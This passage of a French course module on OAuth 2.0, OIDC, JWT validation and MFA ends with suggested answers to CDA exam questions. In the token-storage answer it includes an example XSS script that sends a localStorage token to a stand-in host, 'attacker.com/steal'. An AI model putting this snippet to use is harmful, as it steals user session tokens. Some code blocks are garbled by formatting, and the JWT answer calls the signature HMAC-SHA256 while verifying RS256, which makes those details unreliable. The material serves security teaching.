Les JWT ne sont PAS cryptés, ils sont seulement **signés**. N'importe qui peut décoder un JWT et lire son contenu. La
signature garantit seulement qu'il n'a pas été modifié.

```javascript
// MAUVAIS : données sensibles dans le token
{
    "user_id"
:
    42,
        "credit_card"
:
    "1234-5678-9012-3456", // ❌ JAMAIS FAIRE ÇA
        "ssn"
:
    "123-45-6789" // ❌ JAMAIS FAIRE ÇA
}

// BON : seulement des métadonnées non sensibles
{
    "user_id"
:
    42,
        "email"
:
    "alice@example.com",
        "roles"
:
    ["user", "admin"],
        "iat"
:
    1670000000,
        "exp"
:
    1670003600
}
```

> **Règle n°2** : Toujours vérifier la signature

```php
// Symfony : vérification de signature
use Firebase\JWT\JWT;
use Firebase\JWT\Key;

public function verifyToken(string $token): bool
{
    try {
        $publicKey = file_get_contents('/path/to/public.key');
        
        $decoded = JWT::decode(
            $token,
            new Key($publicKey, 'RS256')
        );
        
        return true;
    } catch (\Exception $e) {
        // Signature invalide ou token malformé
        return false;
    }
}
```

**Contexte** : Ce code vérifie la signature du JWT avec la clé publique du serveur d'autorisation. Si quelqu'un modifie
le contenu du token, la signature ne correspondra plus et la vérification échouera.

> **Règle n°3** : Vérifier l'expiration et l'émetteur

```php
$decoded = JWT::decode($token, new Key($publicKey, 'RS256'));

// Vérifier l'expiration
if ($decoded->exp < time()) {
    throw new \Exception('Token expired');
}

// Vérifier l'émetteur (issuer)
if ($decoded->iss !== 'https://auth.monapp.com') {
    throw new \Exception('Invalid issuer');
}

// Vérifier l'audience (qui peut utiliser ce token)
if (!in_array('my-api', $decoded->aud)) {
    throw new \Exception('Invalid audience');
}
```

**Contexte** : Ces vérifications garantissent que le token est encore valide (`exp`), qu'il a bien été émis par votre
serveur d'autorisation (`iss`), et qu'il est destiné à votre API (`aud`).

### Protection contre les attaques

**XSS (Cross-Site Scripting)**

Si un attaquant peut injecter du JavaScript dans votre page, il peut voler les tokens stockés dans localStorage.

**Protection :**

- Sanitizer toutes les entrées utilisateur
- Utiliser Content Security Policy (CSP)
- Stocker les tokens dans httpOnly cookies (inaccessibles par JS)
- Ou utiliser le memory storage

**CSRF (Cross-Site Request Forgery)**

Un site malveillant pourrait forcer votre navigateur à faire des requêtes vers votre API avec vos cookies.

**Protection :**

- Utiliser le paramètre `state` dans OAuth
- Tokens CSRF pour les requêtes non-GET
- SameSite cookies

**Token Leakage**

Si vos tokens sont compromis, limitez les dégâts :

```javascript
// Tokens de courte durée
{
    "exp"
:
    Date.now() + (15 * 60 * 1000) // 15 minutes
}

// Refresh tokens avec rotation
// À chaque refresh, un nouveau refresh token est émis
// et l'ancien est invalidé
```

---

## 10.10 Multi-Factor Authentication (MFA)

### Qu'est-ce que la MFA ?

L'authentification multi-facteurs repose sur **trois types de facteurs** :

1. **Ce que vous savez** : mot de passe, code PIN
2. **Ce que vous avez** : téléphone, clé de sécurité
3. **Ce que vous êtes** : empreinte digitale, reconnaissance faciale

La MFA combine au moins deux de ces facteurs.

```plantuml
@startuml
start

:Utilisateur entre login + password;

if (Identifiants corrects ?) then (oui)
    :Demande du 2ème facteur;

    if (Type de MFA ?) then (TOTP)
        :Utilisateur entre code 6 chiffres;
    elseif (SMS) then
        :Envoi code par SMS;
        :Utilisateur entre code reçu;
    else (Push)
        :Notification push sur app mobile;
        :Utilisateur valide;
    endif

    if (Code correct ?) then (oui)
        :Authentification réussie;
        stop
    else (non)
        :Authentification échouée;
        stop
    endif
else (non)
    :Authentification échouée;
    stop
endif

@enduml
```

### MFA avec Keycloak

<procedure title="Activer MFA dans Keycloak" id="enable-mfa">
<step>Dans votre realm, aller dans "Authentication"</step>
<step>Sélectionner le flow "browser"</step>
<step>Dupliquer le flow (pour ne pas modifier le défaut)</step>
<step>
Ajouter une exécution "OTP Form"
<list>
<li>Requirement: REQUIRED ou CONDITIONAL</li>
</list>
</step>
<step>Lier ce nouveau flow au realm</step>
</procedure>

```yaml
# Configuration du flow d'authentification avec MFA
Browser Flow:
  1. Cookie (ALTERNATIVE)
  ↓
  2. Identity Provider Redirector (ALTERNATIVE)
  ↓
  3. Forms (ALTERNATIVE)
  ├── Username Password Form (REQUIRED)
  └── OTP Form (REQUIRED) ← MFA activée ici
```

**TOTP (Time-based One-Time Password)**

C'est la méthode la plus courante : un code à 6 chiffres généré par une application (Google Authenticator, Authy, etc.).

<procedure title="Configuration TOTP utilisateur" id="setup-totp">
<step>L'utilisateur se connecte normalement</step>
<step>Keycloak détecte qu'aucun OTP n'est configuré</step>
<step>
Affichage d'un QR code à scanner
<list>
<li>L'utilisateur scanne avec son app authenticator</li>
<li>L'app génère des codes toutes les 30 secondes</li>
</list>
</step>
<step>L'utilisateur entre le code pour confirmer</step>
<step>À chaque connexion future, le code sera demandé</step>
</procedure>

```javascript
// Côté React : gérer la demande de MFA
function LoginCallback() {
    const [needsMFA, setNeedsMFA] = useState(false);
    const [otpCode, setOtpCode] = useState('');

    useEffect(() => {
        userManager.signinRedirectCallback()
            .then(user => {
                console.log('Authenticated:', user);
                navigate('/dashboard');
            })
            .catch(error => {
                if (error.message.includes('mfa_required')) {
                    setNeedsMFA(true);
                }
            });
    }, []);

    const submitMFA = async () => {
        // Soumettre le code OTP
        // (dépend de votre implémentation backend)
        const response = await fetch('/auth/verify-otp', {
            method: 'POST',
            body: JSON.stringify({code: otpCode}),
        });

        if (response.ok) {
            const user = await userManager.signinRedirectCallback();
            navigate('/dashboard');
        }
    };

    if (needsMFA) {
        return (
            <div>
                <h2>Authentification à deux facteurs</h2>
                <p>
                    Entrez le code de votre application
                    d'authentification
                </p>
                <input
                    type="text"
                    maxLength={6}
                    value={otpCode}
                    onChange={e => setOtpCode(e.target.value)}
                    placeholder="123456"
                />
                <button onClick={submitMFA}>Vérifier</button>
            </div>
        );
    }

    return <div>Authentification en cours...</div>;
}
```

**Contexte** : Ce composant gère le cas où Keycloak demande un second facteur. L'utilisateur a entré son mot de passe,
mais avant d'émettre le token, Keycloak demande le code OTP. Une fois le code vérifié, le flux OAuth se termine
normalement.

### Types de MFA disponibles

**SMS** : Code envoyé par message

- Avantage : Facile pour l'utilisateur
- Inconvénient : Vulnérable (SIM swapping)

**Email** : Code envoyé par email

- Avantage : Pas besoin de téléphone
- Inconvénient : Si l'email est compromis, la MFA aussi

**TOTP** : Application authenticator

- Avantage : Très sécurisé, fonctionne hors ligne
- Inconvénient : Nécessite une app tierce

**WebAuthn / FIDO2** : Clés de sécurité physiques (YubiKey)

- Avantage : Le plus sécurisé, résistant au phishing
- Inconvénient : Matériel requis

**Push notification** : Notification sur app mobile

- Avantage : Simple et sécurisé
- Inconvénient : Nécessite une app mobile dédiée

> **Recommandation** : TOTP est un bon compromis entre sécurité et facilité d'utilisation pour la plupart des
> applications. WebAuthn est idéal pour les applications critiques.

---

## Conclusion

Nous avons parcouru un long chemin dans ce module sur la sécurité avancée. Récapitulons ce que vous avez appris :

**Fondamentaux**

- La différence entre authentification et autorisation
- L'évolution des méthodes d'authentification (sessions → tokens)
- Le principe de moindre privilège

**OAuth 2.0 et OIDC**

- Les 4 rôles d'OAuth (Resource Owner, Client, Authorization Server, Resource Server)
- Les différents flows (Authorization Code, Client Credentials)
- Les tokens (Access Token, Refresh Token, ID Token)
- Les scopes et permissions

**Identity Providers**

- Keycloak : installation, configuration, gestion des realms/clients/users
- Auth0 : solution managée avec SDK React
- Configuration des connexions sociales (Google, GitHub)

**Implémentation**

- Intégration OAuth2 avec Symfony (KnpUOAuth2ClientBundle)
- Intégration OIDC avec React (oidc-client-ts)
- Gestion des routes protégées
- Appels API avec tokens

**Fonctionnalités avancées**

- Single Sign-On (SSO) multi-applications
- Single Logout (SLO)
- PKCE pour sécuriser les SPA
- Multi-Factor Authentication (MFA)

**Sécurité**

- JWT best practices (vérification de signature, expiration, émetteur)
- Protection contre XSS, CSRF, token leakage
- Stockage sécurisé des tokens

<!--
### Pour aller plus loin

**Sujets à explorer :**

1. **OAuth 2.1** : Nouvelle version en cours de standardisation qui rend PKCE obligatoire et supprime certains flows
   moins sécurisés

2. **Passkeys / WebAuthn** : L'avenir de l'authentification sans mot de passe

3. **Zero Trust Architecture** : Ne faire confiance à rien par défaut, tout vérifier

4. **Authorization avancée** : RBAC (Role-Based Access Control), ABAC (Attribute-Based), PBAC (Policy-Based)

5. **OAuth for native apps** : Particularités pour iOS/Android
-->


**Ressources recommandées :**

- RFC 6749 : OAuth 2.0 Authorization Framework
- RFC 7519 : JSON Web Token (JWT)
- OpenID Connect Core 1.0
- Documentation Keycloak : https://www.keycloak.org/docs/latest/
- Documentation Auth0 : https://auth0.com/docs
- OWASP Top 10 : https://owasp.org/www-project-top-ten/

---

## Questions techniques pour l'examen CDA

### Question 1 : OAuth 2.0 Fondamentaux

**Q : Expliquez la différence entre authentification et autorisation. Donnez un exemple concret.**

**Réponse suggérée :**

L'authentification répond à "Qui êtes-vous ?", tandis que l'autorisation répond à "Qu'avez-vous le droit de faire ?".

Exemple concret : Lorsque vous vous connectez à votre compte bancaire en ligne :

- **Authentification** : Vous saisissez votre identifiant et mot de passe pour prouver que vous êtes bien le
  propriétaire du compte.
- **Autorisation** : Une fois authentifié, le système vérifie ce que vous pouvez faire. Un compte classique peut
  consulter son solde et faire des virements, tandis qu'un compte pro peut en plus gérer plusieurs sous-comptes et
  émettre des chèques.

OAuth 2.0 est principalement un protocole d'**autorisation**, bien qu'OpenID Connect (OIDC) ajoute une couche d'*
*authentification**.

---

### Question 2 : Flows OAuth

**Q : Quel flow OAuth 2.0 utiliseriez-vous pour une SPA React ? Pourquoi ? Quelles sont les mesures de sécurité à
prendre ?**

**Réponse suggérée :**

Pour une SPA React, on utilise l'**Authorization Code Flow avec PKCE**.

**Pourquoi ?**

- Une SPA ne peut pas garder de secrets (tout le code est dans le navigateur)
- Le Client Credentials Flow nécessite un client secret
- L'Implicit Flow (ancienne méthode) est déprécié car moins sécurisé

**PKCE (Proof Key for Code Exchange)** est essentiel car :

- Il protège contre les attaques par interception du code d'autorisation
- Il génère un `code_verifier` aléatoire et envoie son hash (`code_challenge`)
- Seule l'app qui a généré le challenge peut échanger le code contre un token

**Autres mesures de sécurité :**

- Vérifier le paramètre `state` (protection CSRF)
- Vérifier le `nonce` dans l'ID Token
- Valider la signature des JWT
- Utiliser des access tokens de courte durée (15 minutes)
- Implémenter un refresh token avec rotation

---

### Question 3 : JWT

**Q : Un JWT est-il crypté ? Peut-on y stocker des informations sensibles ? Comment vérifier qu'un JWT n'a pas été
modifié ?**

**Réponse suggérée :**

**Non, un JWT n'est pas crypté par défaut** (il existe JWE - JSON Web Encryption, mais c'est rare). Un JWT est seulement
**signé**.

Cela signifie que n'importe qui peut décoder un JWT et lire son contenu. On peut le faire sur jwt.io ou avec `atob()` en
JavaScript.

**On ne doit JAMAIS stocker d'informations sensibles dans un JWT** : pas de mots de passe, numéros de carte bancaire,
données médicales, etc. On y stocke uniquement des métadonnées non sensibles : user_id, email, rôles, timestamp.

**Vérification de l'intégrité :**

Un JWT contient trois parties séparées par des points :

1. Header : algorithme de signature
2. Payload : les données (claims)
3. Signature : hash cryptographique

Pour vérifier qu'un JWT n'a pas été modifié :

```php
use Firebase\JWT\JWT;
use Firebase\JWT\Key;

$publicKey = file_get_contents('/path/to/public.key');

try {
    $decoded = JWT::decode($token, new Key($publicKey, 'RS256'));
    // Si aucune exception, le token est valide
} catch (\Exception $e) {
    // Token invalide ou modifié
}
```

La signature est calculée avec `HMAC-SHA256(header + payload, secret)`. Si quelqu'un modifie le payload, la signature ne
correspondra plus.

---

### Question 4 : Scopes

**Q : À quoi servent les scopes dans OAuth 2.0 ? Donnez des exemples concrets.**

**Réponse suggérée :**

Les **scopes** définissent les permissions qu'une application demande à l'utilisateur. C'est le principe de moindre
privilège : demander uniquement ce dont on a besoin.

**Exemples concrets :**

Application de gestion de photos qui accède à Google Drive :

- `drive.readonly` : Lire les fichiers (suffisant pour afficher les photos)
- `drive.file` : Accéder uniquement aux fichiers créés par l'app
- `drive` : Accès complet (trop large, à éviter)

Application de calendrier :

- `calendar.readonly` : Voir les événements
- `calendar.events` : Créer/modifier les événements
- `calendar.settings` : Modifier les paramètres du calendrier

**Bonnes pratiques :**

- Demander le minimum nécessaire
- Expliquer clairement à l'utilisateur pourquoi chaque scope est requis
- Permettre à l'utilisateur de révoquer les permissions

```yaml
# Configuration Symfony avec scopes minimaux
knpu_oauth2_client:
  clients:
    google:
      scopes:
        - openid        # Identification de base
        - profile       # Nom et photo
        - email         # Adresse email
        # On ne demande PAS drive, calendar, etc.
```

---

### Question 5 : Keycloak vs Auth0

**Q : Quels sont les avantages et inconvénients de Keycloak par rapport à Auth0 ? Dans quels cas choisir l'un ou l'
autre ?**

**Réponse suggérée :**

**Keycloak (Open Source, Self-hosted)**

Avantages :

- Gratuit et open source
- Contrôle total sur les données
- Aucune limite sur le nombre d'utilisateurs
- Personnalisation complète
- Pas de dépendance à un fournisseur SaaS

Inconvénients :

- Nécessite hébergement et maintenance
- Configuration plus complexe
- Mises à jour manuelles
- Support communautaire uniquement (sauf Red Hat SSO payant)

**Auth0 (SaaS)**

Avantages :

- Aucun hébergement à gérer
- Mises à jour automatiques
- Support professionnel
- Interface admin très intuitive
- Monitoring et analytics intégrés
- Haute disponibilité garantie

Inconvénients :

- Coût qui augmente avec le nombre d'utilisateurs
- Données hébergées chez un tiers
- Moins de contrôle sur l'infrastructure
- Dépendance à un fournisseur

**Quand choisir Keycloak :**

- Budget limité, beaucoup d'utilisateurs
- Exigences de souveraineté des données (RGPD strict)
- Besoin de personnalisation avancée
- Compétences DevOps disponibles en interne

**Quand choisir Auth0 :**

- Besoin de démarrer rapidement
- Pas de compétences DevOps en interne
- Nombre d'utilisateurs modéré
- Budget disponible pour un service managé
- Besoin d'un support professionnel

---

### Question 6 : SSO

**Q : Expliquez le fonctionnement du Single Sign-On (SSO). Comment gérer la déconnexion (Single Logout) ?**

**Réponse suggérée :**

Le **SSO (Single Sign-On)** permet à un utilisateur de se connecter une fois et d'accéder à plusieurs applications sans
se réauthentifier.

**Fonctionnement :**

1. L'utilisateur se connecte à l'App 1
2. Keycloak crée une session centrale (cookie SSO)
3. L'utilisateur visite l'App 2
4. L'App 2 redirige vers Keycloak pour authentification
5. Keycloak détecte la session active (cookie SSO existe)
6. Keycloak authentifie automatiquement sans demander login
7. L'App 2 reçoit les tokens

**Single Logout (SLO) :**

Problème : Si l'utilisateur se déconnecte de l'App 1, il devrait être déconnecté de toutes les apps.

Solutions :

**1. Front-Channel Logout (navigateur)**

- Keycloak envoie des requêtes iframe à toutes les apps enregistrées
- Chaque app supprime sa session locale
- Limite : nécessite que toutes les apps soient accessibles par le navigateur

**2. Back-Channel Logout (serveur)**

- Keycloak appelle directement un endpoint de chaque app
- Plus fiable mais nécessite que les apps exposent un endpoint
- Configuration dans Keycloak : "Admin URL" du client

```javascript
// React : endpoint de logout
app.post('/logout', (req, res) => {
    const {logout_token} = req.body;

    // Vérifier le logout_token (JWT signé par Keycloak)
    // Invalider la session côté app

    res.sendStatus(200);
});
```

**3. Polling (vérification régulière)**

- L'app vérifie périodiquement si la session Keycloak est toujours active
- Simple mais génère du trafic

```javascript
// Vérifier toutes les 5 minutes si la session est active
setInterval(async () => {
    try {
        await userManager.signinSilent();
    } catch (error) {
        // Session expirée, déconnecter l'utilisateur
        await logout();
    }
}, 5 * 60 * 1000);
```

---

### Question 7 : PKCE

**Q : Qu'est-ce que PKCE et pourquoi est-il essentiel pour les applications SPA ?**

**Réponse suggérée :**

**PKCE (Proof Key for Code Exchange)** est une extension d'OAuth 2.0 qui sécurise le flux Authorization Code pour les
clients publics (SPA, apps mobiles).

**Problème résolu :**

Dans le flux classique, le code d'autorisation transite par l'URL du navigateur. Un attaquant pourrait l'intercepter (
par exemple via un navigateur compromis) et l'échanger contre un token.

Les SPA ne peuvent pas garder de `client_secret` (tout le code JavaScript est visible), donc impossible d'authentifier
le client lors de l'échange code → token.

**Solution PKCE :**

1. L'app génère un `code_verifier` aléatoire
2. Elle calcule `code_challenge = SHA256(code_verifier)`
3. Elle envoie le `code_challenge` dans la requête `/authorize`
4. Le serveur OAuth stocke le challenge
5. Après authentification, le serveur renvoie un `code`
6. L'app échange le code contre un token en fournissant le `code_verifier` original
7. Le serveur vérifie que `SHA256(code_verifier) == code_challenge`

**Avantage :**

Même si un attaquant intercepte le code, il ne peut pas l'échanger sans le `code_verifier` qui n'a jamais transité dans
l'URL.

```javascript
// Implémentation (simplifiée)
function generateCodeVerifier() {
    const array = new Uint8Array(32);
    crypto.getRandomValues(array);
    return base64URLEncode(array);
}

function generateCodeChallenge(verifier) {
    const hash = sha256(verifier);
    return base64URLEncode(hash);
}

// Stocké en session (pas envoyé au serveur)
const verifier = generateCodeVerifier();

// Envoyé dans /authorize
const challenge = generateCodeChallenge(verifier);
```

PKCE est maintenant **obligatoire** dans OAuth 2.1 (future version).

---

### Question 8 : Refresh Tokens

**Q : À quoi servent les refresh tokens ? Comment gérer leur rotation ?**

**Réponse suggérée :**

**Rôle des refresh tokens :**

Les access tokens ont une durée de vie courte (15 minutes) pour limiter les dégâts en cas de vol. Mais redemander le mot
de passe toutes les 15 minutes serait insupportable pour l'utilisateur.

Le **refresh token** permet d'obtenir un nouveau access token sans re-authentification. Il a une durée de vie longue (
jours, semaines).

**Analogie :**

- Access token = ticket de métro (valable 1h)
- Refresh token = carte de transport mensuelle (permet d'obtenir de nouveaux tickets)

**Rotation des refresh tokens :**

Problème : Si un refresh token est volé, l'attaquant peut générer des access tokens indéfiniment.

Solution : **Refresh Token Rotation**

À chaque utilisation d'un refresh token :

1. Un nouveau access token EST émis
2. Un nouveau refresh token EST AUSSI émis
3. L'ancien refresh token EST RÉVOQUÉ

```plantuml
@startuml
participant Client
participant "Auth Server" as AS

Client -> AS : POST /token\nrefresh_token=RT1
AS -> AS : Valide RT1
AS -> AS : Génère AT2 + RT2
AS -> AS : Révoque RT1
AS -> Client : {access_token: AT2,\nrefresh_token: RT2}

note right
RT1 est maintenant invalide.
Si quelqu'un tente de l'utiliser,
cela révèle un vol possible.
end note

@enduml
```

**Détection d'utilisation suspecte :**

Si l'ancien refresh token (déjà utilisé) est présenté :

- Cela signifie probablement un vol
- Le serveur peut révoquer TOUS les tokens de cette session
- L'utilisateur doit se réauthentifier

```php
// Pseudo-code côté serveur
if ($refreshToken->isRevoked()) {
    // Token déjà utilisé → possible attack
    $this->revokeAllTokensForUser($user);
    throw new SecurityException('Refresh token replay detected');
}

// Marquer l'ancien comme révoqué
$refreshToken->revoke();

// Générer les nouveaux tokens
$newAccessToken = $this->generateAccessToken($user);
$newRefreshToken = $this->generateRefreshToken($user);

return [
    'access_token' => $newAccessToken,
    'refresh_token' => $newRefreshToken,
];
```

---

### Question 9 : MFA

**Q : Quels sont les différents types d'authentification multi-facteurs (MFA) ? Quels sont leurs avantages et
inconvénients respectifs ?**

**Réponse suggérée :**

La MFA repose sur trois catégories de facteurs :

- Ce que vous **savez** (mot de passe, PIN)
- Ce que vous **avez** (téléphone, clé de sécurité)
- Ce que vous **êtes** (biométrie)

**Types de MFA :**

**1. SMS**

- Avantages : Simple, pas d'app supplémentaire
- Inconvénients : Vulnérable au SIM swapping, dépend du réseau mobile
- Cas d'usage : Grand public, faible criticité

**2. TOTP (Time-based One-Time Password)**

- Principe : Code 6 chiffres généré par une app (Google Authenticator, Authy)
- Avantages : Très sécurisé, fonctionne hors ligne, standard industriel
- Inconvénients : Nécessite une app tierce, synchronisation horloge
- Cas d'usage : Recommandé pour la majorité des applications

**3. Email**

- Avantages : Pas besoin de téléphone, simple
- Inconvénients : Si l'email est compromis, la MFA aussi
- Cas d'usage : Backup si téléphone perdu

**4. WebAuthn / FIDO2**

- Principe : Clé de sécurité physique (YubiKey) ou biométrie (Touch ID)
- Avantages : Le plus sécurisé, résistant au phishing, pas de code à taper
- Inconvénients : Matériel requis, compatibilité navigateur
- Cas d'usage : Comptes critiques (admin, finance)

**5. Push notification**

- Principe : Notification sur app mobile, l'utilisateur accepte/refuse
- Avantages : UX simple, sécurisé
- Inconvénients : Nécessite une app dédiée
- Cas d'usage : Applications bancaires

**Recommandation générale :**

- **TOTP** : Bon compromis pour 90% des cas
- **WebAuthn** : Pour les comptes à haute valeur (admin, finance)
- **SMS** : Uniquement comme backup, jamais seul
- **Biométrie** : En complément, pas comme unique facteur

```yaml
# Keycloak : Politique MFA
Required Actions:
  - Configure OTP (TOTP)

Browser Flow:
  1. Username + Password
  2. OTP (REQUIRED si configuré, sinon CONDITIONAL)

# L'utilisateur doit configurer TOTP au premier login
```

---

### Question 10 : Sécurité des tokens

**Q : Où et comment stocker les tokens côté client (React) de manière sécurisée ? Quels sont les risques ?**

**Réponse suggérée :**

**Options de stockage :**

**1. localStorage**

```javascript
localStorage.setItem('access_token', token);
```

- Avantages : Simple, persiste après fermeture du navigateur
- Inconvénients : **Vulnérable aux attaques XSS** (tout script peut y accéder)
- Verdict : À éviter pour les tokens sensibles

**2. sessionStorage**

```javascript
sessionStorage.setItem('access_token', token);
```

- Avantages : Effacé à la fermeture de l'onglet
- Inconvénients : **Toujours vulnérable XSS**
- Verdict : Légèrement mieux que localStorage, mais toujours risqué

**3. Memory (variable JavaScript)**

```javascript
let accessToken = null;
```

- Avantages : **Pas accessible par script injecté**, XSS-safe
- Inconvénients : Perdu au refresh de page
- Verdict : Le plus sécurisé pour les SPA

**4. HttpOnly Cookies**

```javascript
// Cookie défini par le serveur avec flag HttpOnly
Set - Cookie
:
access_token =
...
;HttpOnly;
Secure;
SameSite = Strict
```

- Avantages : **Pas accessible par JavaScript**, protection XSS
- Inconvénients : Nécessite logique backend, vulnérable CSRF (atténué par SameSite)
- Verdict : Solution recommandée pour les architectures full-stack

**Risques :**

**XSS (Cross-Site Scripting)**

```javascript
// Script malveillant injecté
<script>
    const token = localStorage.getItem('access_token');
    fetch('https://attacker.com/steal', {
    method: 'POST',
    body: JSON.stringify({token})
});
</script>
```

**Protection :**

- Content Security Policy (CSP)
- Sanitization des entrées utilisateur
- Éviter localStorage/sessionStorage

**CSRF (Cross-Site Request Forgery)**

Un site malveillant force votre navigateur à faire des requêtes avec vos cookies.

**Protection :**

- SameSite cookies (`Strict` ou `Lax`)
- Tokens CSRF
- Vérifier l'origine des requêtes

**Recommandation finale :**

Pour une SPA React en production :

```javascript
// Option 1 : Memory + Silent Refresh
class TokenManager {
    #accessToken = null; // Private field

    async getToken() {
        if (!this.#accessToken || this.isExpired()) {
            await this.silentRefresh();
        }
        return this.#accessToken;
    }
}

// Option 2 : HttpOnly Cookies (backend required)
// Le serveur définit le cookie, React n'y touche jamais
fetch('/api/data', {
    credentials: 'include' // Envoie automatiquement les cookies
});
```

**Règle d'or :** Jamais de tokens sensibles dans localStorage en production.

---

### Question 11 : Difference entre OAuth 2.0 et OIDC

**Q : Quelle est la différence entre OAuth 2.0 et OpenID Connect (OIDC) ? Lequel utiliser quand ?**

**Réponse suggérée :**

**OAuth 2.0** est un protocole d'**autorisation**. Il permet à une application d'accéder à des ressources protégées au
nom de l'utilisateur.

**OpenID Connect (OIDC)** est une extension d'OAuth 2.0 qui ajoute une couche d'**authentification**. C'est OAuth 2.0 +
identité.

**Différences clés :**

| Aspect            | OAuth 2.0        | OpenID Connect                  |
|-------------------|------------------|---------------------------------|
| But               | Autorisation     | Authentification + Autorisation |
| Réponse           | Access Token     | Access Token + ID Token         |
| Scope             | Personnalisés    | `openid` obligatoire            |
| Infos utilisateur | Non standardisé  | UserInfo endpoint               |
| Cas d'usage       | Accès API tierce | Login utilisateur               |

**Exemple OAuth 2.0 pur :**

Une app de gestion de photos veut accéder à votre Google Drive.

```javascript
// OAuth 2.0
{
    "access_token"
:
    "ya29.a0AfH6...",
        "token_type"
:
    "Bearer",
        "expires_in"
:
    3600,
        "scope"
:
    "https://www.googleapis.com/auth/drive.readonly"
}
```

L'app obtient un token pour lire votre Drive, mais elle ne sait pas qui vous êtes.

**Exemple OIDC :**

Vous vous connectez à une application avec votre compte Google.

```javascript
// OIDC
{
    "access_token"
:
    "ya29.a0AfH6...",
        "id_token"
:
    "eyJhbGciOiJSUzI1Ni...",  // ← En plus !
        "token_type"
:
    "Bearer",
        "expires_in"
:
    3600,
        "scope"
:
    "openid profile email"
}
```

L'ID Token (JWT) contient vos informations :

```json
{
  "sub": "110169484474386276334",
  "name": "Alice Doe",
  "email": "alice@example.com",
  "picture": "https://lh3.googleusercontent.com/...",
  "iat": 1670000000,
  "exp": 1670003600
}
```

**Quand utiliser quoi :**

**OAuth 2.0 seul :**

- Accès à une API tierce sans login
- Machine-to-machine (Client Credentials)
- Délégation de permissions à une app

**OIDC :**

- Login utilisateur (SSO)
- Récupération du profil utilisateur
- Multi-tenant (identification du tenant via ID Token)

**En pratique :**

La plupart des cas utilisent OIDC car vous voulez généralement à la fois :

- Authentifier l'utilisateur (qui est-ce ?)
- Autoriser des actions (que peut-il faire ?)

```yaml
# Configuration Keycloak pour OIDC
Client ID: mon-app
Client Protocol: openid-connect
Access Type: public
Standard Flow Enabled: ON  # Authorization Code + OIDC

# Scopes
  openid    # Active OIDC, génère l'ID Token
  profile   # Ajoute name, picture, etc.
  email     # Ajoute email, email_verified
```

---

### Question 12 : Token Validation côté backend

**Q : Comment un backend Symfony doit-il valider un token JWT reçu d'un client React ?**

**Réponse suggérée :**

La validation d'un JWT côté backend est cruciale car on ne peut jamais faire confiance au client.

**Étapes de validation :**

**1. Vérifier la structure**

```php
$parts = explode('.', $token);
if (count($parts) !== 3) {
    throw new \Exception('Invalid JWT structure');
}
```

**2. Décoder et vérifier la signature**

```php
use Firebase\JWT\JWT;
use Firebase\JWT\Key;

// Récupérer la clé publique depuis Keycloak
$publicKey = $this->getKeycloakPublicKey();

try {
    $decoded = JWT::decode(
        $token,
        new Key($publicKey, 'RS256')
    );
} catch (\Exception $e) {
    throw new \Exception('Invalid signature');
}
```

**3. Vérifier l'expiration**

```php
$now = time();

if ($decoded->exp < $now) {
    throw new \Exception('Token expired');
}

if ($decoded->iat > $now) {
    throw new \Exception('Token used before issue time');
}

if (isset($decoded->nbf) && $decoded->nbf > $now) {
    throw new \Exception('Token not yet valid');
}
```

**4. Vérifier l'émetteur (issuer)**

```php
$expectedIssuer = 'http://localhost:8080/realms/mon-app';

if ($decoded->iss !== $expectedIssuer) {
    throw new \Exception('Invalid issuer');
}
```

**5. Vérifier l'audience**

```php
$expectedAudience = 'symfony-api';

if (!in_array($expectedAudience, (array)$decoded->aud)) {
    throw new \Exception('Invalid audience');
}
```

**6. Vérifier les scopes/permissions**

```php
// Les rôles/scopes peuvent être dans différents claims
// selon la config Keycloak
$roles = $decoded->realm_access->roles ?? [];

if (!in_array('user', $roles)) {
    throw new \Exception('Insufficient permissions');
}
```

**Récupération de la clé publique Keycloak :**

```php
class KeycloakService
{
    private string $keycloakUrl = 
        'http://localhost:8080/realms/mon-app';
    
    public function getPublicKey(): string
    {
        // Keycloak expose ses clés publiques via JWKS
        $jwksUrl = $this->keycloakUrl . 
            '/protocol/openid-connect/certs';
        
        $response = file_get_contents($jwksUrl);
        $jwks = json_decode($response, true);
        
        // Extraire la clé utilisée pour signer
        foreach ($jwks['keys'] as $key) {
            if ($key['use'] === 'sig') {
                // Convertir JWK en PEM
                return $this->jwkToPem($key);
            }
        }
        
        throw new \Exception('No signing key found');
    }
    
    private function jwkToPem(array $jwk): string
    {
        // Utiliser une bibliothèque comme web-token/jwt-framework
        // pour convertir JWK → PEM
        // ...
    }
}
```

**Implémentation avec Symfony Security :**

```php
// src/Security/Authenticator/JwtAuthenticator.php
use Symfony\Component\Security\Http\Authenticator\
    AbstractAuthenticator;
use Symfony\Component\Security\Http\Authenticator\Passport\
    Badge\UserBadge;
use Symfony\Component\Security\Http\Authenticator\Passport\
    SelfValidatingPassport;

class JwtAuthenticator extends AbstractAuthenticator
{
    public function supports(Request $request): ?bool
    {
        return $request->headers->has('Authorization');
    }
    
    public function authenticate(Request $request): Passport
    {
        $authHeader = $request->headers->get('Authorization');
        $token = str_replace('Bearer ', '', $authHeader);
        
        // Valider le token
        $payload = $this->jwtValidator->validate($token);
        
        // Charger l'utilisateur
        return new SelfValidatingPassport(
            new UserBadge(
                $payload->sub,
                fn($userId) => $this->userRepository->find($userId)
            )
        );
    }
    
    // ...
}
```

**Attention :** Ne jamais faire confiance à un token sans vérifier la signature. Un attaquant pourrait modifier le
payload et changer son rôle de `user` à `admin`.

---

### Question 13 : Gestion des erreurs OAuth

**Q : Quelles erreurs OAuth peuvent survenir et comment les gérer correctement côté client ?**

**Réponse suggérée :**

**Erreurs courantes dans le flow OAuth :**

**1. `invalid_request`**

- Cause : Paramètres manquants ou malformés
- Solution : Vérifier la configuration (client_id, redirect_uri, scope)

```javascript
// Erreur dans la redirection callback
const error = new URLSearchParams(window.location.search).get('error');

if (error === 'invalid_request') {
    console.error('Configuration OAuth incorrecte');
    // Logger l'erreur côté serveur pour investigation
}
```

**2. `unauthorized_client`**

- Cause : Le client n'est pas autorisé à utiliser ce grant type
- Solution : Vérifier la config Keycloak (Standard Flow enabled ?)

**3. `access_denied`**

- Cause : L'utilisateur a refusé l'autorisation
- Solution : Informer l'utilisateur, proposer de réessayer

```javascript
if (error === 'access_denied') {
    return (
        <div>
            <h2>Autorisation refusée</h2>
            <p>
                Vous avez refusé l'accès.
                L'application ne peut pas fonctionner sans ces permissions.
            </p>
            <button onClick={() => login()}>
                Réessayer
            </button>
        </div>
    );
}
```

**4. `invalid_scope`**

- Cause : Un scope demandé n'est pas supporté
- Solution : Vérifier les scopes disponibles dans la config Keycloak

**5. `server_error`**

- Cause : Erreur interne du serveur d'autorisation
- Solution : Logger l'erreur, afficher un message d'erreur générique

